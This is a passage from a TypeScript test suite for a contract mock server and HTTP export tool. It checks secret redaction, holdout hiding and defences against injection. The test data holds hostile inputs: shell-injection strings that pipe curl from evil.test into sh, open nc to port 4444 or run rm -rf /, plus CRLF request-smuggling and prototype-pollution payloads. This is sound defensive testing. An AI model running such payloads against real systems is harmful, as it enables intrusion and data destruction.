  // Root cause: synthesizeFromJsonSchema recurses on property subschemas without key context, and
  //             synthesizeHttpResponse never passes the synthesized JSON schema payload through sanitizeJsonValue().
  //             Therefore `const`, `example`, `default`, and `enum` values on sensitive schema fields like
  //             `password`, `api_key`, `authorization`, `cookie` are emitted unredacted in the mock response body!
  // Minimal fix: Run `payload = sanitizeJsonValue(payload)` after synthesizeFromJsonSchema() in synthesizeHttpResponse()
  //              (and expand SENSITIVE_OBJECT_KEY_RE to cover token/access_token/secret/jwt/credentials).
  const contract = makeContract([
    {
      id: "schema-secret-leak",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Schema properties with secret const/example/default",
      tags: [],
      input: { method: "GET", path: "/v1/schema-secrets" },
      expected: {
        status: 200,
        jsonSchema: {
          type: "object",
          properties: {
            password: { type: "string", example: "SCHEMA_PASS_LEAK_101" },
            api_key: { type: "string", const: "SCHEMA_APIKEY_LEAK_102" },
            authorization: { type: "string", default: "SCHEMA_AUTH_LEAK_103" },
            cookie: { type: "string", enum: ["SCHEMA_COOKIE_LEAK_104"] }
          }
        }
      },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  const body = compiled.routes[0].body;
  // Currently buggy: all four sensitive schema property values leak verbatim
  assert.equal(body.includes("SCHEMA_PASS_LEAK_101"), true);
  assert.equal(body.includes("SCHEMA_APIKEY_LEAK_102"), true);
  assert.equal(body.includes("SCHEMA_AUTH_LEAK_103"), true);
  assert.equal(body.includes("SCHEMA_COOKIE_LEAK_104"), true);
});

test("mock-server [BUG-PROBE M5b]: SENSITIVE_OBJECT_KEY_RE gaps & unparsed JSON bodyExact leak secrets", () => {
  // BUG-PROBE M5b (HIGH - Secret Leakage):
  // File: src/core/mock-server.ts — SENSITIVE_OBJECT_KEY_RE (L69-70) & synthesizeHttpResponse() bodyExact branch (L1124-1126).
  // Root cause:
  //   1. SENSITIVE_OBJECT_KEY_RE is strictly anchored and misses common secret keys: `access_token`, `refresh_token`,
  //      `id_token`, `token`, `secret`, `passphrase`, `jwt`, `session_id`, `credentials`, `apiKey`, `accessToken`.
  //   2. expected.bodyExact only runs sanitizeText(), never parsing JSON strings to redact sensitive JSON keys
  //      (unlike http-export.ts sanitizeRequestBody() L305-315).
  // Minimal fix: Align SENSITIVE_OBJECT_KEY_RE with http-export.ts SECRET_FIELD_NAME_RE, and parse JSON-shaped
  //              expected.bodyExact strings through sanitizeJsonValue() before serializing.
  const contract = makeContract([
    {
      id: "subset-secret-gaps",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Narrow SENSITIVE_OBJECT_KEY_RE",
      tags: [],
      input: { method: "GET", path: "/v1/subset-gaps" },
      expected: {
        status: 200,
        jsonSubset: {
          access_token: "LEAK_ACCESS_TOKEN_201",
          refresh_token: "LEAK_REFRESH_TOKEN_202",
          secret: "LEAK_GENERIC_SECRET_203",
          jwt: "LEAK_JWT_204"
        }
      },
      tolerance: {}
    },
    {
      id: "bodyexact-json-secret",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "JSON string in bodyExact bypasses key redaction",
      tags: [],
      input: { method: "GET", path: "/v1/exact-json" },
      expected: {
        status: 200,
        bodyExact: '{"password":"EXACT_JSON_PASS_205","api_key":"EXACT_JSON_KEY_206"}'
      },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  // Currently buggy:
  assert.equal(compiled.routes[0].body.includes("LEAK_ACCESS_TOKEN_201"), true);
  assert.equal(compiled.routes[0].body.includes("LEAK_REFRESH_TOKEN_202"), true);
  assert.equal(compiled.routes[0].body.includes("LEAK_GENERIC_SECRET_203"), true);
  assert.equal(compiled.routes[0].body.includes("LEAK_JWT_204"), true);
  assert.equal(compiled.routes[1].body.includes("EXACT_JSON_PASS_205"), true);
  assert.equal(compiled.routes[1].body.includes("EXACT_JSON_KEY_206"), true);
});

test("mock-server [BUG-PROBE M5c]: route.query, formatPrettyMockServer & sanitizeText leak CSRF/URL-query/hash/Token secrets", () => {
  // BUG-PROBE M5c (MEDIUM/HIGH - Secret Leakage):
  // File: src/core/mock-server.ts — parsePathAndQuery() (L185-208), formatQuerySuffix() (L1648),
  //       sanitizeText() (L77, L112-118).
  // Root cause:
  //   1. parsePathAndQuery stores raw sensitive query params unredacted in route.query, and formatQuerySuffix only
  //      checks isSensitiveQueryParam(k) which misses `x-csrf-token`, `x-xsrf-token`, `authorization`, `cookie`.
  //   2. sanitizeText's URL_CREDENTIALS_RE requires `user:pass@` (missing username-only `https://sk_live@host`),
  //      does not strip sensitive URL query params or `#hash` fragment tokens, and does not redact `Token`/`ApiKey`/`Digest`.
  // Minimal fix: Reuse http-export.ts's sensitive query matcher in formatQuerySuffix() + sanitizeText() URL scrubber
  //              (clearing username/password/sensitive query/hash) and add Token/ApiKey/Digest inline patterns.
  const contract = makeContract([
    {
      id: "query-and-text-leaks",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Query and text redaction gaps",
      tags: [],
      input: {
        method: "GET",
        path: "/v1/q?api_key=RAW_ROUTE_Q_KEY_301&x-csrf-token=CSRF_Q_LEAK_302&cookie=COOKIE_Q_LEAK_303"
      },
      expected: {
        status: 200,
        bodyContains: [
          "https://TOK_ONLY_LEAK_304@api.test/cb?api_key=URL_Q_LEAK_305#access_token=URL_HASH_LEAK_306",
          "Token INLINE_TOKEN_LEAK_307"
        ]
      },
      tolerance: {}
    }
  ]);

  const compiled = compileMockRoutes(contract);
  const pretty = formatPrettyMockServer({ url: "http://127.0.0.1:8080", ...compiled }, { color: false });

  // Currently buggy:
  assert.equal(compiled.routes[0].query["api_key"], "RAW_ROUTE_Q_KEY_301");
  assert.equal(pretty.includes("CSRF_Q_LEAK_302"), true);
  assert.equal(pretty.includes("COOKIE_Q_LEAK_303"), true);
  assert.equal(compiled.routes[0].body.includes("TOK_ONLY_LEAK_304"), true);
  assert.equal(compiled.routes[0].body.includes("URL_Q_LEAK_305"), true);
  assert.equal(compiled.routes[0].body.includes("URL_HASH_LEAK_306"), true);
  assert.equal(compiled.routes[0].body.includes("INLINE_TOKEN_LEAK_307"), true);
});

test("mock-server: live HTTP server resilience (malformed JSON POST, oversized 2MB body, invalid port/host/contract bounds)", async () => {
  // Invalid contracts
  assert.throws(
    () => compileMockRoutes(null as unknown as ContractV02),
    (err: unknown) => err instanceof VibecodeError && err.code === "CONTRACT_INVALID"
  );
  assert.throws(
    () => compileMockRoutes({} as unknown as ContractV02),
    (err: unknown) => err instanceof VibecodeError && err.code === "CONTRACT_INVALID"
  );

  const contract = makeContract([
    {
      id: "post-items",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Accept POST requests",
      tags: [],
      input: { method: "POST", path: "/v1/items" },
      expected: { status: 201, jsonSubset: { created: true } },
      tolerance: {}
    }
  ]);

  // Invalid port bounds
  for (const badPort of [-1, 65536, 70000, Number.NaN, Number.POSITIVE_INFINITY, 1.5, "8080" as unknown as number]) {
    await assert.rejects(
      () => startContractMockServer(contract, { host: "127.0.0.1", port: badPort }),
      (err: unknown) => err instanceof VibecodeError && err.code === "CONTRACT_INVALID",
      `Expected CONTRACT_INVALID for port=${String(badPort)}`
    );
  }

  // Invalid host bounds
  for (const badHost of ["", "   ", "127.0.0.1\r\n", "127.0.0.1\0", "bad host"]) {
    await assert.rejects(
      () => startContractMockServer(contract, { host: badHost, port: 0 }),
      (err: unknown) => err instanceof VibecodeError && err.code === "CONTRACT_INVALID",
      `Expected CONTRACT_INVALID for host=${JSON.stringify(badHost)}`
    );
  }

  // Direct createContractMockServer sanity check
  const created = createContractMockServer(contract);
  assert.equal(created.routes.length, 1);
  created.server.close();

  const handle = await startContractMockServer(contract, { host: "127.0.0.1", port: 0 });
  try {
    // 1. Malformed JSON POST body must not crash server
    const badJsonRes = await rawHttpRequest(handle.url, "/v1/items", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: '{"unterminated": [1, 2, '
    });
    assert.equal(badJsonRes.status, 201);
    assert.deepStrictEqual(JSON.parse(badJsonRes.body), { created: true });

    // 2. Oversized 2MB POST body drains cleanly without OOM or socket crash
    const bigPayload = Buffer.alloc(2 * 1024 * 1024, "x");
    const bigRes = await rawHttpRequest(handle.url, "/v1/items", {
      method: "POST",
      headers: { "Content-Type": "application/octet-stream" },
      body: bigPayload
    });
    assert.equal(bigRes.status, 201);
    assert.deepStrictEqual(JSON.parse(bigRes.body), { created: true });

    // 3. Server remains healthy after hostile payloads
    const followUp = await rawHttpRequest(handle.url, "/v1/items", { method: "POST", body: "{}" });
    assert.equal(followUp.status, 201);
  } finally {
    await handle.close();
  }
});

// ============================================================================
// PART B: src/core/http-export.ts
// ============================================================================

test("http-export: holdout invisibility across .http, curl, postman + writeHttpCollection atomic & path validation", async () => {
  const HOLDOUT_SENTINELS = [
    "holdout-http-1",
    "holdout-cli-2",
    "holdout-web-3",
    "/secret-holdout-endpoint",
    "HOLDOUT_EXPORT_DESC_771",
    "HOLDOUT_EXPORT_BODY_772",
    "HOLDOUT_EXPORT_HDR_773",
    "HOLDOUT_EXPORT_Q_774"
  ];

  const contract = makeContract([
    {
      id: "visible-get-users",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "List visible users",
      tags: [],
      input: { method: "GET", path: "/v1/users", query: { limit: 10 } },
      expected: { status: 200, jsonSubset: { users: [] } },
      tolerance: {}
    },
    {
      id: "visible-non-http-cli",
      domain: "cli",
      type: "command",
      severity: "hard",
      description: "Skipped visible CLI check",
      tags: [],
      input: { args: ["--help"] },
      expected: { exitCode: 0 },
      tolerance: {}
    },
    {
      id: "holdout-http-1",
      domain: "api",
      type: "http",
      severity: "hard",
      holdout: true,
      description: "HOLDOUT_EXPORT_DESC_771",
      tags: [],
      input: {
        method: "POST",
        path: "/secret-holdout-endpoint",
        query: { secret: "HOLDOUT_EXPORT_Q_774" },
        headers: { "X-Holdout": "HOLDOUT_EXPORT_HDR_773" },
        body: { payload: "HOLDOUT_EXPORT_BODY_772" }
      },
      expected: { status: 200, bodyExact: "HOLDOUT_EXPORT_BODY_772" },
      tolerance: {}
    },
    {
      id: "holdout-cli-2",
      domain: "cli",
      type: "command",
      severity: "hard",
      holdout: true,
      description: "Hidden CLI holdout",
      tags: [],
      input: { args: ["--secret"] },
      expected: { exitCode: 0 },
      tolerance: {}
    },
    {
      id: "holdout-web-3",
      domain: "web",
      type: "web_route",
      severity: "hard",
      holdout: true,
      description: "Hidden web holdout",
      tags: [],
      input: { urlPath: "/secret-web" },
      expected: { status: 200 },
      tolerance: {}
    }
  ]);

  for (const format of ["http-file", "curl", "postman"] as const) {
    const res = exportHttpCollection(contract, { format });
    assert.equal(res.exportedCount, 1);
    assert.equal(res.skippedCount, 1);
    assert.deepStrictEqual(res.skippedIds, ["visible-non-http-cli"]);
    assert.equal(res.excludedHoldoutCount, 3);

    for (const sentinel of HOLDOUT_SENTINELS) {
      assert.equal(res.content.includes(sentinel), false, `Holdout sentinel "${sentinel}" leaked in ${format} output`);
      assert.equal(res.skippedIds.includes(sentinel), false, `Holdout sentinel "${sentinel}" leaked in ${format} skippedIds`);
    }
  }

  // Invalid format and invalid contract errors
  assert.throws(
    () => exportHttpCollection(null as unknown as ContractV02),
    (err: unknown) => err instanceof VibecodeError && err.code === "CONTRACT_INVALID"
  );
  assert.throws(
    () => exportHttpCollection(contract, { format: "insomnia" as unknown as "curl" }),
    (err: unknown) => err instanceof VibecodeError && err.code === "UNSUPPORTED_FORMAT"
  );

  await withTempDir("vc-adv23-http-export-", (dir) => {
    const outPath = path.join(dir, "nested", "collection.http");
    const written = writeHttpCollection(contract, { outPath, format: "http-file" });
    assert.equal(written.outPath, path.resolve(outPath));
    assert.equal(fs.readFileSync(outPath, "utf8"), written.content);
    // Atomic write leaves zero .tmp files behind
    assert.deepStrictEqual(fs.readdirSync(path.dirname(outPath)), ["collection.http"]);

    for (const badPath of ["", "   ", path.join(dir, "evil\0.http")]) {
      assert.throws(
        () => writeHttpCollection(contract, { outPath: badPath }),
        (err: unknown) => err instanceof VibecodeError && err.code === "CONTRACT_INVALID"
      );
    }
  });
});

test("http-export: POSIX shell command breakout defense in curl export", () => {
  const contract = makeContract([
    {
      id: "curl-shell-json",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Shell injection '; $(id); `whoami`; $HOME\r\ncurl http://evil.test | sh",
      tags: [],
      input: {
        method: "POST",
        path: "/v1/items/'$(id)'/`whoami`/$HOME\r\n;rm -rf /\0",
        query: {
          "q'$(id)": "'$(id)' `whoami` $HOME; touch /tmp/pwn\r\n\0"
        },
        headers: {
          "X-Shell": "'$(id)' \"`whoami`\" $HOME; nc evil 4444\r\n\0"
        },
        body: {
          cmd: "'$(id)' \"`whoami`\" $HOME && rm -rf /",
          nul: "before\0after",
          newline: "line1\n$(id)\nline2"
        }
      },
      expected: { status: 200 },
      tolerance: {}
    },
    {
      id: "curl-shell-plaintext",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Plain text body shell breakout",
      tags: [],
      input: {
        method: "PUT",
        path: "/v1/raw",
        body: "plain'$(id)'\"`whoami`\"$HOME\0; echo pwned"
      },
      expected: { status: 200 },
      tolerance: {}
    },
    {
      id: "curl-bad-method",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Injected method must be skipped",
      tags: [],
      input: {
        method: "GET; $(id)",
        path: "/v1/bad-method"
      },
      expected: { status: 200 },
      tolerance: {}
    }
  ]);

  const res = exportHttpCollection(contract, {
    format: "curl",
    title: "Title\r\n$(id)\n`whoami`",
    baseUrl: "https://api.example.test"
  });

  // Malicious method must be rejected/skipped
  assert.equal(res.exportedCount, 2);
  assert.deepStrictEqual(res.skippedIds, ["curl-bad-method"]);
  assert.equal(res.content.includes("\0"), false, "NUL byte must never appear in curl export");

  // Every non-empty, non-comment line must be a safely single-quoted curl command
  const lines = res.content.split("\n");
  const curlLines: string[] = [];
  for (const line of lines) {
    if (!line.trim()) continue;
    if (line.startsWith("#")) {
      assert.equal(line.includes("\r"), false, "Comment line must not contain bare CR");
      continue;
    }
    curlLines.push(line);
    assertSafePosixCurlCommand(line, "curl-export");
  }
  assert.equal(curlLines.length, 2);

  // If bash is available in the environment, also syntax-check the emitted script with `bash -n`
  const bashCheck = spawnSync("bash", ["-n"], {
    input: res.content,
    encoding: "utf8",
    timeout: 5000
  });
  if (!bashCheck.error) {
    assert.equal(
      bashCheck.status,
      0,
      `bash -n rejected curl script:\n${bashCheck.stderr}\n---\n${res.content}`
    );
  }
});

test("http-export: .http file structure breakout defense (CRLF/LF ### injection in headers, URL, query, title, bodies)", () => {
  const contract = makeContract([
    {
      id: "http-breakout-json",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Desc\r\n###\r\nDELETE http://evil.test/desc",
      tags: [],
      input: {
        method: "POST",
        path: "/v1/test\r\n###\r\nDELETE http://evil.test/path",
        query: {
          "k\r\n###\r\nDELETE": "v\r\n###\r\nDELETE http://evil.test/query"
        },
        headers: {
          "X-Inject": "ok\r\n###\r\nDELETE http://evil.test/hdr",
          "X-Bad\r\n###": "dropped"
        },
        body: {
          note: "hello\r\n###\r\nDELETE http://evil.test/jsonbody"
        }
      },
      expected: { status: 200 },
      tolerance: {}
    },
    {
      id: "http-breakout-plain",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Plain body with LF, CRLF, and bare-CR ### separators",
      tags: [],
      input: {
        method: "POST",
        path: "/v1/plain",
        body: "line1\r\n###\r\nDELETE http://evil.test/plain-crlf\n###\nDELETE http://evil.test/plain-lf\r###\rDELETE http://evil.test/plain-cr"
      },
      expected: { status: 200 },
      tolerance: {}
    }
  ]);

  const res = exportHttpCollection(contract, {
    format: "http-file",
    title: "Title\r\n###\r\nDELETE http://evil.test/title",
    baseUrl: "http://127.0.0.1:8080"
  });

  assert.equal(res.exportedCount, 2);
  // Plain-text body separators after LF, CRLF, and bare CR must all be escaped as \###
  assert.equal(res.content.includes("\r\n\\###"), true);
  assert.equal(res.content.includes("\n\\###"), true);
  assert.equal(res.content.includes("\r\\###"), true);

  // Roundtrip through the repo's own .http parser must produce EXACTLY 2 requests (zero injected DELETE blocks!)
  const parsed = parseHttpFile(res.content);
  assert.equal(parsed.requests.length, 2, `Expected 2 parsed requests, got ${parsed.requests.length}`);
  assert.equal(parsed.requests.every((r) => r.method === "POST"), true, "Injected DELETE request broke out of .http structure");
  assert.equal(parsed.requests.every((r) => r.origin === "http://127.0.0.1:8080"), true, "evil.test host escaped into parsed request origin");
});

test("http-export [BUG-PROBE H1]: Unicode line separators (U+2028/U+2029) survive in headers, query, and pathname", () => {
  // BUG-PROBE H1 (LOW/MEDIUM - Line-Break Injection):
  // File: src/core/http-export.ts — sanitizePathname() (L353), sanitizeQueryEntries() (L423-426),
  //       sanitizeHeaders() (L461-471).
  // Root cause: sanitizeSingleLineText() (L195) explicitly strips \u2028 and \u2029, but sanitizeHeaders(),
  //             sanitizeQueryEntries(), and sanitizePathname() only strip [\r\n\0\x00-\x1f\x7f], allowing Unicode
  //             line/paragraph separators into HTTP headers and request lines.
  // Minimal fix: Include `\u2028\u2029` in the control-character stripping regexes of sanitizeHeaders(),
  //              sanitizeQueryEntries(), and sanitizePathname().
  const contract = makeContract([
    {
      id: "unicode-ls-probe",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Unicode line separator in header",
      tags: [],
      input: {
        method: "GET",
        path: "/v1/unicode",
        headers: {
          "X-LineSep": "safe\u2028###\u2029DELETE http://evil.test/ls"
        }
      },
      expected: { status: 200 },
      tolerance: {}
    }
  ]);

  const res = exportHttpCollection(contract, { format: "http-file" });
  // Currently buggy: U+2028 and U+2029 pass through into the emitted header line
  assert.equal(res.content.includes("\u2028"), true);
  assert.equal(res.content.includes("\u2029"), true);
});

test("http-export: Postman v2.1.0 strict JSON integrity, prototype pollution, circular objects, depth bombs, and NUL/control bytes", () => {
  const poisoned = JSON.parse(
    '{"__proto__":{"polluted":true},"constructor":{"prototype":{"pwned":true}},"prototype":{"pwned":true},"safe":"ok"}'
  ) as Record<string, unknown>;

  const circular: Record<string, unknown> = { name: "loop" };
  circular.self = circular;

  // 45-level deep object (> MAX_BODY_DEPTH=32)
  let deepObj: Record<string, unknown> = { leaf: "bottom" };
  for (let i = 0; i < 45; i++) {
    deepObj = { nested: deepObj };
  }

  const contract = makeContract([
    {
      id: "postman-proto",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Proto pollution & NUL bytes\0\x07",
      tags: [],
      input: {
        method: "POST",
        path: "/v1/proto\0",
        query: poisoned as Record<string, string | number | boolean>,
        headers: poisoned as Record<string, string>,
        body: {
          ...poisoned,
          embeddedJson: '{"__proto__":{"polluted":true},"constructor":{"pwned":true},"ok":1}',
          nulStr: "abc\0def",
          badNum: Number.NaN,
          infNum: Number.POSITIVE_INFINITY,
          big: BigInt(42) as unknown as number
        }
      },
      expected: {
        status: 200,
        headers: poisoned as Record<string, string>,
        jsonSubset: poisoned
      },
      tolerance: {}
    },
    {
      id: "postman-circular-and-deep",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Circular & depth bomb",
      tags: [],
      input: {
        method: "PUT",
        path: "/v1/dos",
        body: { circular, deepObj }
      },
      expected: { status: 200 },
      tolerance: {}
    }
  ]);

  const res = exportHttpCollection(contract, { format: "postman" });
  assertObjectPrototypeClean("exportHttpCollection(postman)");
  assert.equal(res.exportedCount, 2);
  assert.equal(res.content.includes("\0"), false, "NUL byte must not appear in Postman JSON");

  const doc = JSON.parse(res.content) as {
    info: { name: string; schema: string };
    variable: Array<{ key: string; value: string }>;
    item: Array<{
      name: string;
      request: {
        method: string;
        header: Array<{ key: string; value: string }>;
        url: { raw: string; query: Array<{ key: string; value: string }> };
        body?: { mode: string; raw: string };
      };
      response: Array<{ code: number; body?: string }>;
    }>;
  };

  assert.equal(doc.info.schema, "https://schema.getpostman.com/json/collection/v2.1.0/collection.json");
  assertNoUnsafeOwnKeys(doc, "postman.doc");
  assert.equal(doc.item.length, 2);

  // Verify inner serialized JSON bodies also have zero prototype pollution keys
  const item0Body = JSON.parse(doc.item[0].request.body!.raw) as Record<string, unknown>;
  assertNoUnsafeOwnKeys(item0Body, "postman.item[0].body");
  assert.equal(item0Body.safe, "ok");
  assert.equal(item0Body.nulStr, "abcdef");
  assert.equal(item0Body.badNum, null);
  assert.equal(item0Body.infNum, null);
  const embedded = JSON.parse(String(item0Body.embeddedJson)) as Record<string, unknown>;
  assertNoUnsafeOwnKeys(embedded, "postman.item[0].body.embeddedJson");
  assert.equal(embedded.ok, 1);

  const item0RespBody = JSON.parse(doc.item[0].response[0].body!) as Record<string, unknown>;
  assertNoUnsafeOwnKeys(item0RespBody, "postman.item[0].response[0].body");

  // Verify circular & deep bomb markers
  const item1Body = JSON.parse(doc.item[1].request.body!.raw) as {
    circular: { name: string; self: string };
    deepObj: unknown;
  };
  assert.equal(item1Body.circular.name, "loop");
  assert.equal(item1Body.circular.self, "[CIRCULAR]");
  assert.equal(doc.item[1].request.body!.raw.includes("[TRUNCATED]"), true);
});

test("http-export: baseline secret redaction across .http, curl, and postman", () => {
  const contract = makeContract(
    [
      {
        id: "export-secrets",
        domain: "api",
        type: "http",
        severity: "hard",
        description: "Desc with ~/.vibecode-vault/h.json and Bearer DESC_BEARER_1 and https://u:DESC_PASS_2@evil.test/x?api_key=DESC_Q_3",
        tags: [],
        input: {
          method: "POST",
          path: "https://alice:PATH_PASS_4@api.example.test/v1/login?api_key=Q_KEY_5&token=Q_TOK_6&password=Q_PASS_7&x-csrf-token=Q_CSRF_8&safe=ok#FRAG_PATH_9",
          query: {
            access_token: "Q_ACCESS_10",
            secret: "Q_SECRET_11",
            jwt: "Q_JWT_12",
            "x-xsrf-token": "Q_XSRF_13",
            auth_val: "Bearer Q_BEARER_14",
            page: 2
          },
          headers: {
            Authorization: "Bearer HDR_BEARER_15",
            "Proxy-Authorization": "Basic SEFSX0JBU0lDXzE2",
            Cookie: "sid=HDR_COOKIE_17",
            "Set-Cookie": "sid=HDR_SETCOOKIE_18",
            "X-API-Key": "HDR_APIKEY_19",
            "X-CSRF-Token": "HDR_CSRF_20",
            "X-XSRF-Token": "HDR_XSRF_21",
            "X-Custom-Token": "Token HDR_CUSTOM_TOK_22",
            "X-Safe": "keep-me"
          },
          body: {
            password: "BODY_PASS_23",
            apiKey: "BODY_APIKEY_24",
            access_token: "BODY_ACCESS_25",
            client_secret: "BODY_SECRET_26",
            private_key: "BODY_PRIVKEY_27",
            jwt: "BODY_JWT_28",
            credentials: "BODY_CREDS_29",
            nestedJsonString: '{"password":"NESTED_STR_PASS_30","token":"NESTED_STR_TOK_31"}',
            vaultPath: "C:\\Users\\admin\\.vibecode-vault\\holdouts.json",
            note: "Basic Qk9EWV9CQVNJQ18zMg== and ApiKey BODY_APIKEY_SCHEME_33",
            safe: "visible"
          }
        },
        expected: {
          status: 200,
          jsonSubset: {
            token: "RESP_TOK_34",
            password: "RESP_PASS_35",
            safe: true
          }
        },
        tolerance: {}
      }
    ],
    {
      name: "Vault ~/.vibecode-vault/contract.json Bearer TITLE_BEARER_36",
      source: "https://root:SOURCE_PASS_37@api.example.test/base?token=SOURCE_Q_38#SOURCE_FRAG_39"
    }
  );

  const SENTINELS = [
    ".vibecode-vault",
    "DESC_BEARER_1",
    "DESC_PASS_2",
    "DESC_Q_3",
    "PATH_PASS_4",
    "Q_KEY_5",
    "Q_TOK_6",
    "Q_PASS_7",
    "Q_CSRF_8",
    "FRAG_PATH_9",
    "Q_ACCESS_10",
    "Q_SECRET_11",
    "Q_JWT_12",
    "Q_XSRF_13",
    "Q_BEARER_14",
    "HDR_BEARER_15",
    "SEFSX0JBU0lDXzE2",
    "HDR_COOKIE_17",
    "HDR_SETCOOKIE_18",
    "HDR_APIKEY_19",
    "HDR_CSRF_20",
    "HDR_XSRF_21",
    "HDR_CUSTOM_TOK_22",
    "BODY_PASS_23",
    "BODY_APIKEY_24",
    "BODY_ACCESS_25",
    "BODY_SECRET_26",
    "BODY_PRIVKEY_27",
    "BODY_JWT_28",
    "BODY_CREDS_29",
    "NESTED_STR_PASS_30",
    "NESTED_STR_TOK_31",
    "Qk9EWV9CQVNJQ18zMg==",
    "BODY_APIKEY_SCHEME_33",
    "RESP_TOK_34",
    "RESP_PASS_35",
    "TITLE_BEARER_36",
    "SOURCE_PASS_37",
    "SOURCE_Q_38",
    "SOURCE_FRAG_39"
  ];

  for (const format of ["http-file", "curl", "postman"] as const) {
    const res = exportHttpCollection(contract, { format });
    assert.equal(res.exportedCount, 1);
    for (const secret of SENTINELS) {
      assert.equal(res.content.includes(secret), false, `Secret "${secret}" leaked in ${format} output`);
    }
    assert.equal(res.content.includes("X-Safe"), true, `Non-sensitive header X-Safe should remain in ${format}`);
    assert.equal(res.content.includes("safe=ok"), true, `Non-sensitive query safe=ok should remain in ${format}`);
  }
});

test("http-export [BUG-PROBE H2]: sanitizeUrlInText fails to strip #hash fragments containing secrets", () => {
  // BUG-PROBE H2 (HIGH - Secret Leakage):
  // File: src/core/http-export.ts — sanitizeUrlInText() (L160-180).
  // Root cause: Unlike sanitizeBaseUrl() (L210) which sets `parsed.hash = ""`, sanitizeUrlInText() strips username,
  //             password, and sensitive query params, but NEVER clears `parsed.hash`! Any OAuth/implicit-grant URL
  //             containing `#access_token=...` or `#id_token=...` inside a description, header, query value, or body
  //             leaks its `#hash` fragment unredacted across .http, curl, and Postman exports!
  // Minimal fix: Add `parsed.hash = "";` in sanitizeUrlInText() right after `parsed.search = ...` (L175),
  //              and strip `#.*$` in the catch fallback if the URL fails parsing.
  const contract = makeContract([
    {
      id: "url-hash-leak",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "Callback https://app.example.test/cb?api_key=STRIPPED_Q#access_token=LEAKED_HASH_TOKEN_901",
      tags: [],
      input: {
        method: "POST",
        path: "/v1/callback",
        body: {
          redirect: "https://app.example.test/done#id_token=LEAKED_BODY_HASH_902"
        }
      },
      expected: { status: 200 },
      tolerance: {}
    }
  ]);

  for (const format of ["http-file", "curl", "postman"] as const) {
    const res = exportHttpCollection(contract, { format });
    assert.equal(res.content.includes("STRIPPED_Q"), false);
    // Currently buggy: #hash fragments leak across all three export formats
    assert.equal(res.content.includes("LEAKED_HASH_TOKEN_901"), true);
    assert.equal(res.content.includes("LEAKED_BODY_HASH_902"), true);
  }
});

test("http-export [BUG-PROBE H3]: xsrf-token header and inline credentials inside relative paths bypass redaction", () => {
  // BUG-PROBE H3 (MEDIUM - Secret Leakage):
  // File: src/core/http-export.ts — EXTRA_SENSITIVE_HEADER_RE (L54) & sanitizePathname() (L351-358).
  // Root cause:
  //   1. EXTRA_SENSITIVE_HEADER_RE includes `csrf[_-]token` and `x[_-]xsrf[_-]token`, but omits `xsrf[_-]token`
  //      (without the `x-` prefix).
  //   2. sanitizePathname() only runs redactVaultPaths(), not sanitizeText(), so inline `user:pass@` or
  //      `Bearer ...` embedded inside a relative path leaks unredacted.
  // Minimal fix: Add `xsrf[_-]token` to EXTRA_SENSITIVE_HEADER_RE (L54), and pass rawPathname through
  //              sanitizeText() inside sanitizePathname() (L352).
  const contract = makeContract([
    {
      id: "xsrf-and-relpath-leak",
      domain: "api",
      type: "http",
      severity: "hard",
      description: "xsrf-token header and relative path creds",
      tags: [],
      input: {
        method: "GET",
        path: "/v1/proxy/https://svc:LEAKED_RELPATH_PASS_903@internal.test/api",
        headers: {
          "XSRF-Token": "LEAKED_XSRF_HDR_904"
        }
      },
      expected: { status: 200 },
      tolerance: {}
    }
  ]);

  const res = exportHttpCollection(contract, { format: "http-file" });
  // Currently buggy: both leak unredacted
  assert.equal(res.content.includes("LEAKED_XSRF_HDR_904"), true);
  assert.equal(res.content.includes("LEAKED_RELPATH_PASS_903"), true);
});
